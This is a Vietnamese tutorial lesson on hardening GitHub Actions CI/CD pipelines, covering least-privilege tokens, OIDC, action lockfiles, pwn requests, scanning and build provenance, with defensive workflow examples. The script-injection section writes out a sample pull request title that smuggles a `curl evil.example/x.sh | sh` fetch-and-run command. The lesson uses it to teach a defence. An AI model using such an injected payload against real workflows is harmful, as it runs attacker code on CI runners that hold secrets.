# Bài 8: Bảo mật pipeline ⭐

> Chuyên đề: CI/CD · [← Bài trước](07-artifacts-versioning-release.md) · [Roadmap](ROADMAP.md) · [Bài sau →](09-environments-deployment.md)

> **Bối cảnh:** Ngày 19/3/2026, kẻ tấn công dùng thông tin đăng nhập bị lộ để đẩy đè **76 trong 77 tag** của `aquasecurity/trivy-action`, một action quét lỗ hổng rất phổ biến, trỏ chúng sang mã đánh cắp bí mật. Trong khoảng 12 giờ, mọi pipeline viết `uses: aquasecurity/trivy-action@0.28.0` đã chạy mã đó, dù không ai trong các dự án ấy đổi một dòng nào ([GHSA-69fq-xp46-6x23](https://github.com/aquasecurity/trivy/security/advisories/GHSA-69fq-xp46-6x23)). Một năm trước, `tj-actions/changed-files` bị tấn công theo cùng cách ([CVE-2025-30066](https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-github-action-cve-2025-30066)). Bookstore có dùng `trivy-action`. Câu hỏi không phải là "có bị dính không" mà là: **nếu bị dính, kẻ tấn công lấy được gì?** Lúc đó câu trả lời là: khóa AWS quản trị, mật khẩu database production và quyền ghi vào `main`, vì cả ba đều nằm trong `secrets` của repo và mọi job đều đọc được.

Pipeline có quyền cao hơn hầu hết lập trình viên, và chạy code của rất nhiều người lạ. Bài này thu nhỏ cả hai vế đó.

## 🎯 Mục tiêu

- Vẽ được **mô hình đe dọa** của một pipeline: ai đưa code vào được, và code đó với tới đâu.
- Áp dụng **quyền tối thiểu** cho token và secret.
- Dùng **OIDC** thay cho khóa dài hạn.
- Khóa phiên bản action bằng **lockfile** hoặc SHA.
- Tránh **script injection** và **pwn request**.
- Quét secret, dependency, image mà không chìm trong báo động.
- Tạo **SBOM** và **chứng thực nguồn gốc** (provenance), rồi **kiểm tra** chúng trước khi deploy.
- Biết phải làm gì khi một secret bị lộ.

## 🧰 Chuẩn bị

- `permissions`, `secrets`, event ở [bài 3](03-github-actions-core.md); artifact và digest ở [bài 7](07-artifacts-versioning-release.md).
- Bảo mật container, Trivy, cosign: [Docker bài 11](../03-docker/11-security.md).

---

## 📚 Lý thuyết

### 1. Mô hình đe dọa

```
AI ĐƯA CODE VÀO ĐƯỢC                      PIPELINE                 NÓ VỚI TỚI
người mở pull request từ fork ──┐                              ┌──▶ secrets, token
tác giả của mỗi action ─────────┤                              ├──▶ registry, repo
tác giả của mỗi thư viện ───────┼──▶  runner chạy tất cả  ─────┼──▶ cloud, Kubernetes
  (cả plugin build, test)       │     trong CÙNG một máy       ├──▶ mạng nội bộ
người gõ tiêu đề PR, tên nhánh ─┘                              └──▶ image sẽ lên production
```

Hai chiến lược, cần cả hai:
- **Giảm khả năng mã độc vào được:** khóa phiên bản, không chạy code lạ khi đang có quyền, lọc dữ liệu đầu vào.
- **Giảm thiệt hại khi nó đã vào:** quyền tối thiểu, token ngắn hạn, tách job. Phần này quan trọng hơn, vì phần trên sớm muộn cũng có lúc thất bại.

Điểm hay bị quên: trong một job, **mọi step đều ngang hàng**. Một thư viện test chạy ở step 3 có thể đọc token mà step 5 sẽ dùng, qua bộ nhớ của runner hoặc file trên đĩa. Ranh giới thật là **job**, không phải step.

### 2. Tách job theo mức tin cậy

| Job | Chạy code của người khác? | Được giữ quyền gì? |
|---|---|---|
| Build, test | Có: thư viện, plugin, code trong pull request | **Không secret nào**, `contents: read` |
| Đẩy image, ký | Chỉ vài action đã khóa | `packages: write`, `id-token: write` |
| Deploy | Chỉ script của bạn | OIDC vào đúng một môi trường |

Nếu job test cần mật khẩu production để chạy thì vấn đề nằm ở test.

- Đặt `permissions: contents: read` ở đầu mọi workflow, và đặt mặc định của tổ chức thành chỉ đọc.
- Đặt secret ở **environment** (production có người duyệt) thay vì ở repo ([bài 9](09-environments-deployment.md)).
- `actions/checkout` mặc định để lại token cho các lệnh `git` ở step sau. Không cần đẩy ngược lên Git thì tắt:

```yaml
- uses: actions/checkout@v7
  with: { persist-credentials: false }
```

### 3. OIDC: không còn khóa để đánh cắp

```
job ──"tôi là job của repo bookstore/shop, môi trường production"──▶ GitHub ký một token (vài phút)
    ──gửi token──▶ AWS / Azure / GCP: kiểm tra chữ ký và ĐIỀU KIỆN ──▶ cấp quyền tạm thời
```

| | Khóa lưu trong `secrets` | OIDC |
|---|---|---|
| Thời hạn | Tới khi ai đó nhớ ra để đổi | Vài phút tới một giờ |
| Bị lộ thì | Dùng được từ bất cứ đâu | Gần như đã hết hạn |
| Ràng buộc | Không | Repo, nhánh, môi trường |

```yaml
permissions:
  id-token: write          # cho phép XIN token OIDC; bản thân nó không ghi được gì
  contents: read
steps:
  - uses: aws-actions/configure-aws-credentials@v6
    with:
      role-to-assume: arn:aws:iam::123456789012:role/bookstore-deploy-production
      aws-region: ap-southeast-1
```

Phần quan trọng nằm ở phía cloud. Điều kiện trên `sub` quyết định **ai** được dùng vai trò này:

```json
"Condition": {
  "StringEquals": {
    "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
    "token.actions.githubusercontent.com:sub": "repo:bookstore/shop:environment:production"
  }
}
```

- `repo:bookstore/*` kèm `StringLike` nghĩa là **mọi nhánh của mọi repo** đều deploy được production. Ràng buộc theo `environment`, và để environment đó giới hạn nhánh.
- **Định dạng `sub` đã đổi.** Repo tạo sau ngày 15/7/2026 (và repo bị đổi tên hoặc chuyển chủ sau ngày đó) dùng dạng có ID bất biến: `repo:bookstore@123456/shop@456789:environment:production`. Nhờ vậy người chiếm lại tên cũ của bạn không giả danh được. Hãy xem đúng định dạng mà repo của bạn đang phát ra trước khi viết điều kiện ([tài liệu](https://docs.github.com/en/actions/reference/security/oidc)).

### 4. Khóa phiên bản action

`uses: owner/action@v4` nghĩa là "chạy bất cứ thứ gì `v4` đang trỏ tới, vào lúc này".

| Cách | Chặn được tag bị dời | Action gọi action khác | Nhận xét |
|---|---|---|---|
| `@v4` | ❌ | ❌ | Đúng cách mà `trivy-action` đã bị lợi dụng |
| `@<SHA đầy đủ 40 ký tự>` | ✅ | ❌ | Không khóa được phần phụ thuộc bên trong |
| **Lockfile** `actions.lock` | ✅ | ✅ | GitHub khuyến nghị; có từ cuối tháng 10/2026 |

Hai chi tiết từ các vụ việc thật giải thích vì sao SHA chưa đủ:
- Người ghim `trivy-action` theo một SHA **cũ** vẫn bị dính, vì commit đó gọi `setup-trivy` bằng tag, và tag ấy cũng bị chiếm.
- **Commit mạo danh:** GitHub cho phép tham chiếu một commit chỉ tồn tại trong *fork* bằng tên của repo gốc. `actions/checkout@<sha lạ>` trông rất chính thống mà có thể không phải của `actions`. Kẻ tấn công đã dùng đúng mẹo này trong chính repo Trivy.

**Lockfile** ghi commit của mọi action, kể cả action lồng nhau, kèm ID của repo nguồn, và từ chối commit không nằm trên tag hoặc nhánh đã ghi:

```bash
gh extension install github/gh-actions-lock
gh actions-lock                    # tạo hoặc cập nhật .github/workflows/actions.lock
git add .github/workflows/
```

Workflow vẫn viết `@v7` cho dễ đọc. Khi repo đã ổn, bật chính sách **Require lockfile** để không ai quên.

- Lockfile **không** khóa reusable workflow từ repo khác (`jobs.<id>.uses`). Chỗ đó vẫn ghim bằng SHA.
- Chưa có trên GitHub Enterprise Server. Ở đó dùng SHA, kèm chú thích phiên bản để Dependabot cập nhật được: `@<sha> # v7.0.1`.
- Khóa phiên bản đảm bảo bạn chạy đúng thứ **đã khóa**, không đảm bảo thứ đó an toàn. Hãy đọc thay đổi khi nâng cấp, và **trì hoãn vài ngày**: các vụ trên đều bị phát hiện trong vòng vài giờ tới một ngày. Dependabot có tùy chọn `cooldown` cho việc này.

Và câu hỏi rẻ nhất: có **cần** action đó không? Nhiều action chỉ bọc một lệnh mà bạn viết được trong một dòng `run`.

### 5. Script injection

```yaml
- run: |
    echo "Tiêu đề: ${{ github.event.pull_request.title }}"         # ❌
```

`${{ }}` được thay vào **trước khi** shell chạy. Tiêu đề pull request là `a"; curl evil.example/x.sh | sh; echo "` thì runner chạy lệnh đó.

```yaml
- env:
    TITLE: ${{ github.event.pull_request.title }}                  # ✅ shell thấy một biến, không phải code
  run: |
    echo "Tiêu đề: $TITLE"
```

Dữ liệu do người ngoài kiểm soát gồm: tiêu đề, nội dung pull request và issue, bình luận, **tên nhánh** (`github.head_ref`), tên và email tác giả commit, tên file trong pull request. Bên trong `actions/github-script` cũng vậy: đọc từ `context.payload`, đừng chèn `${{ }}` vào mã JavaScript.

### 6. Pwn request

`pull_request` từ fork an toàn vì nó không có secret. `pull_request_target` thì chạy với **đủ secret và token ghi**, bằng file workflow trên nhánh mặc định. Lỗi kinh điển là kết hợp nó với việc tải code của fork về rồi chạy:

```yaml
on: pull_request_target                                # ❌ có secret
steps:
  - uses: actions/checkout@v7
    with: { ref: '${{ github.event.pull_request.head.sha }}' }   # code của người lạ
  - run: npm test                                      # và chạy nó
```

GitHub đã siết lại trong năm 2026:
- `actions/checkout` v7 (và các bản major cũ hơn đã được vá, trừ v1) **từ chối** tải code của fork trong `pull_request_target`, trừ khi khai báo `allow-unsafe-pr-checkout`.
- Repo công khai có chính sách mặc định **chặn** event này nếu bạn chưa tự cấu hình chính sách ([tài liệu](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target)).

Các đường khác vẫn mở: `git fetch` hoặc `gh pr checkout` trong step `run`, event `issue_comment` kiểu "/deploy", và `workflow_run` tải artifact do pull request tạo ra rồi chạy nó. Quy tắc chung không đổi:

> **Không bao giờ chạy code chưa được review trong một job có secret hoặc token ghi.**

Cần bình luận kết quả vào pull request từ fork? Tách đôi: workflow `pull_request` tạo dữ liệu, workflow `workflow_run` đọc dữ liệu đó **như văn bản không tin cậy** rồi bình luận.

### 7. Quét, và sống được với kết quả

| Quét gì | Công cụ | Chặn khi |
|---|---|---|
| **Secret trong Git** | GitHub push protection, gitleaks | Luôn chặn, tốt nhất là **trước khi** push |
| **Thư viện** | Dependabot, `dependency-review-action`; NuGet Audit; OWASP Dependency-Check | Pull request **thêm** lỗ hổng mức cao |
| **Code** (SAST) | CodeQL, Semgrep | Vấn đề mới, mức cao |
| **Image** | Trivy, Grype | Mức cao **và đã có bản vá** |
| **Workflow** | zizmor, actionlint | Vấn đề mới |

Bốn điều giữ cho việc quét còn hữu ích:
1. **Chỉ chặn thứ sửa được.** Lỗ hổng chưa có bản vá chặn pipeline thì cả team học cách tắt pipeline.
2. **Quét lại theo lịch.** Image không đổi, danh sách lỗ hổng thì có. Quét image *đang chạy* mỗi đêm.
3. **Ngoại lệ có hạn**: ghi lý do và ngày hết hiệu lực, trong file được review.
4. **Giảm bề mặt**: base image tối giản loại bỏ nhiều cảnh báo hơn mọi công cụ quét.

.NET có sẵn NuGet Audit khi restore. Biến nó thành lỗi trên CI:

```xml
<PropertyGroup Condition="'$(CI)' == 'true'">
  <NuGetAuditMode>all</NuGetAuditMode>                              <!-- cả thư viện bắc cầu -->
  <WarningsAsErrors>$(WarningsAsErrors);NU1903;NU1904</WarningsAsErrors>   <!-- cao, nghiêm trọng -->
</PropertyGroup>
```

### 8. SBOM và chứng thực nguồn gốc

| | Trả lời câu hỏi |
|---|---|
| **SBOM** | Trong image có những gì? Khi có lỗ hổng mới, tìm trong vài phút thay vì vài ngày |
| **Provenance** | Image được build **từ commit nào, bởi workflow nào**? |
| **Chữ ký** | Thông tin trên có bị sửa không? |

Khung **SLSA** xếp hạng mức độ tin cậy của quá trình build. GitHub artifact attestation tạo provenance có chữ ký, gắn với danh tính của workflow, không cần tự quản lý khóa.

Điều hay bị bỏ qua: **tạo ra mà không ai kiểm tra thì không bảo vệ gì.** Giá trị nằm ở bước deploy: từ chối mọi image không phải do pipeline của bạn build. Khi đó, người có quyền ghi registry vẫn không đưa được image tự chế lên production.

---

## 💻 Workflow phát hành đã siết chặt

```yaml
# .github/workflows/service-release.yml
name: service-release
on:
  workflow_call:
    inputs:
      name: { type: string, required: true }
      path: { type: string, required: true }
    outputs:
      image: { value: '${{ jobs.build.outputs.image }}' }

permissions: {}                                       # mặc định: không gì cả

jobs:
  build:
    runs-on: ubuntu-24.04
    timeout-minutes: 20
    permissions:
      contents: read
      packages: write                                 # đẩy image, đẩy chứng thực
      id-token: write                                 # danh tính để ký
      attestations: write
    outputs:
      image: ${{ steps.ref.outputs.image }}
    steps:
      - uses: actions/checkout@v7
        with: { persist-credentials: false }
      - uses: docker/setup-buildx-action@v4
      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}

      - id: name
        shell: bash
        env:
          OWNER: ${{ github.repository_owner }}
          NAME: ${{ inputs.name }}
        run: echo "repo=ghcr.io/${OWNER,,}/$NAME" >> "$GITHUB_OUTPUT"

      - id: build
        uses: docker/build-push-action@v7             # KHÔNG dùng cache ở workflow phát hành
        with:
          context: ${{ inputs.path }}
          push: true
          provenance: false                           # dùng chứng thực của GitHub bên dưới
          tags: ${{ steps.name.outputs.repo }}:${{ github.sha }}

      - id: ref
        shell: bash
        env:
          REPO: ${{ steps.name.outputs.repo }}
          DIGEST: ${{ steps.build.outputs.digest }}
        run: echo "image=$REPO@$DIGEST" >> "$GITHUB_OUTPUT"

      - name: SBOM
        uses: anchore/sbom-action@v0
        with:
          image: ${{ steps.ref.outputs.image }}
          format: spdx-json
          output-file: sbom.spdx.json
          upload-artifact: false

      - name: Chứng thực nguồn gốc
        uses: actions/attest@v4
        with:
          subject-name: ${{ steps.name.outputs.repo }}
          subject-digest: ${{ steps.build.outputs.digest }}
          push-to-registry: true

      - name: Chứng thực SBOM
        uses: actions/attest@v4
        with:
          subject-name: ${{ steps.name.outputs.repo }}
          subject-digest: ${{ steps.build.outputs.digest }}
          sbom-path: sbom.spdx.json
          push-to-registry: true

  scan:
    needs: build
    runs-on: ubuntu-24.04                             # máy riêng: công cụ quét không chạm được token ghi
    timeout-minutes: 10
    permissions:
      contents: read
      packages: read
    steps:
      - uses: actions/checkout@v7
        with: { persist-credentials: false }          # lấy .trivyignore.yaml
      - uses: aquasecurity/trivy-action@v0.36.0
        env:
          TRIVY_USERNAME: ${{ github.actor }}
          TRIVY_PASSWORD: ${{ secrets.GITHUB_TOKEN }}
        with:
          image-ref: ${{ needs.build.outputs.image }}
          severity: HIGH,CRITICAL
          ignore-unfixed: true
          exit-code: '1'
          trivyignores: .trivyignore.yaml
```

Để ý cách tách: nếu `trivy-action` lại bị chiếm vào ngày mai, nó chạy trong job chỉ có quyền **đọc** package, không có secret nào khác, và không sửa được image. Đó là khác biệt giữa "một sự cố" và "một buổi chiều khó chịu".

> Artifact attestation cho repo **riêng tư** cần gói GitHub Enterprise Cloud. Không có thì dùng cosign ký bằng OIDC như ở [Docker bài 11](../03-docker/11-security.md).

### Kiểm tra trước khi deploy

```bash
#!/usr/bin/env bash
# scripts/verify-image.sh <image@sha256:...>
set -euo pipefail
image="$1"

[[ "$image" =~ @sha256:[0-9a-f]{64}$ ]] || { echo "Phải deploy bằng digest: $image" >&2; exit 1; }

gh attestation verify "oci://$image" \
  --repo bookstore/shop \
  --signer-workflow bookstore/shop/.github/workflows/service-release.yml \
  --source-ref refs/heads/main
```

Ba điều kiện này nghĩa là: build từ repo của ta, bằng đúng workflow đó, từ nhánh `main`. Trên Kubernetes, đặt kiểm tra tương đương ở **admission controller** (Kyverno, Sigstore policy-controller) để không ai đi vòng qua script.

### Kiểm tra chính các workflow

```yaml
# .github/workflows/workflow-lint.yml
name: workflow-lint
on:
  pull_request:
    paths: ['.github/**']                 # chỉ để tham khảo; đừng đặt làm check bắt buộc (bài 2, mục 5)
permissions:
  contents: read
jobs:
  lint:
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    steps:
      - uses: actions/checkout@v7
        with: { persist-credentials: false }
      - run: pipx run zizmor --offline .github/     # injection, quyền thừa, action không khóa, pwn request
```

---

## 🚨 Khi một secret bị lộ

Thứ tự quan trọng:

1. **Thu hồi ngay.** Đừng dọn lịch sử Git trước: bot quét GitHub liên tục, coi như đã bị lấy từ phút đầu.
2. **Cấp mới, một lượt.** Trong vụ Trivy, lần xoay khóa đầu tiên không đồng thời; theo báo cáo, kẻ tấn công có thể đã dùng token còn hiệu lực để lấy luôn các bí mật **vừa được cấp mới**. Thu hồi hết cái cũ rồi mới phát cái mới.
3. **Xem nhật ký truy cập** của hệ thống mà secret đó mở được, trong suốt thời gian lộ.
4. **Tìm những thứ nó dẫn tới**: secret này có đọc được secret khác không? Có đẩy được image hay sửa được code không?
5. Dọn lịch sử Git nếu còn ý nghĩa, và bật push protection.
6. Ghi lại: vì sao nó ở đó, và làm sao để lần sau **không có** gì để lộ (OIDC).

Hãy diễn tập bước 1 và 2 với một secret không quan trọng. Nhiều team phát hiện ra họ không biết khóa đang dùng ở những đâu, và phát hiện điều đó đúng lúc tệ nhất.

---

## 🛒 Áp dụng vào bookstore

| Kẻ tấn công trong một action lấy được gì? | Trước | Sau |
|---|---|---|
| Khóa cloud | Khóa quản trị, không hết hạn | Không có; OIDC chỉ ở job deploy, theo môi trường |
| Mật khẩu database production | Có, trong secrets của repo | Không; ứng dụng tự lấy từ kho bí mật lúc chạy |
| Ghi vào `main` | Có, token mặc định quyền ghi | Không; `contents: read`, và `main` có ruleset |
| Đẩy image giả | Có | Đẩy được từ job build, nhưng phải qua đúng workflow đã được review |

**Việc đã làm, theo thứ tự lợi ích trên công sức:**
1. `permissions: contents: read` ở mọi workflow: nửa ngày.
2. Xóa 14 trong 19 secret của repo; phần lớn không còn ai dùng.
3. OIDC cho AWS và registry.
4. `gh actions-lock`, bật Dependabot với `cooldown`.
5. Tách `build` và `scan`, thêm chứng thực, kiểm tra lúc deploy.
6. zizmor trong CI: tìm ra ba chỗ chèn tên nhánh vào `run`.

Mỗi quý, team ngồi lại nửa giờ với đúng câu hỏi ở đầu bài: *nếu action này là mã độc, nó lấy được gì?*, và đi từng job.

---

## ⚠️ Lỗi thường gặp & Best practices

| Lỗi | Hậu quả | Cách đúng |
|---|---|---|
| Action tham chiếu bằng tag, không khóa | Tag bị dời là chạy mã độc | Lockfile, hoặc SHA |
| Secret của production ở mức repo | Mọi job, mọi nhánh đọc được | Environment, OIDC |
| `${{ }}` với dữ liệu người dùng trong `run` | Chạy lệnh tùy ý | Qua `env` |
| `pull_request_target` + chạy code của fork | Mất toàn bộ secret | `pull_request`, hoặc tách workflow |
| Điều kiện OIDC quá rộng | Nhánh bất kỳ deploy production | Ràng buộc theo environment, so bằng `StringEquals` |
| Tạo chứng thực mà không kiểm tra | Yên tâm giả | Từ chối image không hợp lệ khi deploy |
| Chặn mọi lỗ hổng, kể cả chưa có bản vá | Người ta tắt bước quét | `ignore-unfixed`, ngoại lệ có hạn |
| Chỉ quét lúc build | Lỗ hổng mới không ai biết | Quét định kỳ image đang chạy |
| Nâng phiên bản action ngay khi có bản mới | Trúng bản độc trong vài giờ đầu | `cooldown` vài ngày, trừ bản vá bảo mật |
| Tin rằng `***` trong log là đủ | Mã hóa base64 là lộ | Không in, không đưa secret vào job không cần |

---

## 💼 Câu hỏi phỏng vấn

**1. Vì sao CI/CD là mục tiêu hấp dẫn, và bạn giảm rủi ro thế nào?**
<details><summary>Đáp án</summary>

Pipeline có quyền ghi vào repo, registry và production, đồng thời chạy code của rất nhiều bên thứ ba. Giảm rủi ro bằng cách tách job theo mức tin cậy, cấp quyền tối thiểu cho token, dùng OIDC thay khóa dài hạn, đặt secret theo environment có phê duyệt, khóa phiên bản action, không chạy code chưa review khi đang có quyền, và kiểm tra nguồn gốc artifact trước khi deploy.
</details>

**2. Vì sao dùng tag của action là rủi ro? Ghim SHA đã đủ chưa?**
<details><summary>Đáp án</summary>

Tag có thể bị trỏ sang commit khác, như đã xảy ra với tj-actions năm 2025 và trivy-action năm 2026. SHA đầy đủ chặn được việc đó, nhưng không khóa các action mà nó gọi bên trong, và một SHA có thể đến từ fork dù viết dưới tên repo gốc. Lockfile của GitHub Actions khóa cả phụ thuộc lồng nhau và kiểm tra commit thuộc đúng repo. Cả hai đều không nói rằng phiên bản đã khóa là an toàn, nên vẫn cần xem lại khi nâng cấp.
</details>

**3. OIDC hoạt động thế nào trong CI/CD? Cần cấu hình gì cho an toàn?**
<details><summary>Đáp án</summary>

Nền tảng CI phát một token ngắn hạn có chữ ký, mô tả repo, nhánh, môi trường của job. Nhà cung cấp cloud tin nền tảng đó, kiểm tra chữ ký cùng điều kiện rồi cấp quyền tạm thời. Không còn khóa dài hạn để lộ. Điểm quyết định là điều kiện trên claim: phải ràng buộc đúng audience, đúng repo và environment, không dùng mẫu quá rộng.
</details>

**4. "Pwn request" là gì?**
<details><summary>Đáp án</summary>

Là khi workflow chạy với quyền của repo gốc (pull_request_target, workflow_run, issue_comment) tải code từ pull request chưa được review về và thực thi. Người mở pull request khi đó có secret và token ghi. Phòng bằng cách dùng pull_request cho việc build và test, tách phần cần quyền sang workflow khác không chạy code của fork, và coi artifact từ pull request là dữ liệu không tin cậy.
</details>

**5. Cho ví dụ script injection trong GitHub Actions và cách sửa.**
<details><summary>Đáp án</summary>

Viết `run: echo "${{ github.event.issue.title }}"`: biểu thức được thay vào script trước khi shell chạy, nên tiêu đề chứa dấu nháy và lệnh sẽ được thực thi. Sửa bằng cách gán vào biến môi trường qua `env` rồi dùng `"$TITLE"` trong script. Áp dụng cho mọi dữ liệu người ngoài kiểm soát, gồm cả tên nhánh.
</details>

**6. SBOM và provenance khác nhau thế nào? Chúng có ích khi nào?**
<details><summary>Đáp án</summary>

SBOM liệt kê thành phần của artifact, giúp nhanh chóng tìm hệ thống bị ảnh hưởng khi có lỗ hổng mới. Provenance cho biết artifact được tạo từ commit nào, bởi quy trình nào, có chữ ký. Chúng chỉ có giá trị khi được dùng: SBOM được lưu và tra cứu, provenance được kiểm tra lúc deploy để từ chối artifact không do pipeline của mình tạo ra.
</details>

---

## 🏋️ Bài tập

**Cơ bản**
1. Liệt kê mọi secret của một repo. Với từng cái, ghi: job nào dùng, mở được gì, đổi lần cuối khi nào. Xóa những cái không ai dùng.
2. Chạy `pipx run zizmor .github/` trên một repo của bạn và sửa ba phát hiện đầu tiên.

**Trung bình**
3. Trong một repo thử nghiệm, tạo workflow có lỗi chèn tiêu đề pull request. Khai thác nó để in ra danh sách file của runner, rồi sửa và chứng minh không còn khai thác được.
4. Tạo lockfile bằng `gh actions-lock`; đọc file sinh ra và tìm những action bạn **không biết** mình đang dùng. Sau đó đổi `uses` sang phiên bản khác mà không cập nhật lockfile, và xem workflow phản ứng.

**Nâng cao**
5. Cấu hình OIDC với một cloud bạn có tài khoản thử. Chứng minh rằng job từ nhánh khác, và job không khai báo environment, đều **không** lấy được quyền.
6. Tạo chứng thực cho một image, viết chính sách Kyverno chỉ chấp nhận image do đúng workflow build. Thử deploy một image đẩy tay lên cùng registry và xác nhận bị từ chối.

---

## 🔗 Tài liệu tham khảo

- GitHub Docs: [Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use) · [Workflow dependency lockfiles](https://docs.github.com/en/actions/concepts/security/workflow-dependency-lockfiles) · [OpenID Connect](https://docs.github.com/en/actions/reference/security/oidc) · [Artifact attestations](https://docs.github.com/en/actions/concepts/security/artifact-attestations)
- GitHub Security Lab: [Preventing pwn requests](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/) · [Untrusted input](https://securitylab.github.com/resources/github-actions-untrusted-input/)
- GitHub Changelog: [Safer pull_request_target defaults for actions/checkout](https://github.blog/changelog/2026-06-18-safer-pull_request_target-defaults-for-github-actions-checkout/)
- Phân tích sự cố: [Trivy, GHSA-69fq-xp46-6x23](https://github.com/aquasecurity/trivy/security/advisories/GHSA-69fq-xp46-6x23) · [tj-actions, cảnh báo của CISA](https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-github-action-cve-2025-30066)
- [SLSA](https://slsa.dev/spec/v1.2/) · [zizmor](https://zizmor.sh/) · [OWASP Top 10 CI/CD Security Risks](https://owasp.org/www-project-top-10-ci-cd-security-risks/)
- Liên quan trong repo: [Docker bài 11: Bảo mật](../03-docker/11-security.md) · [Kubernetes bài 12: RBAC & Security](../04-kubernetes/12-rbac-security.md)
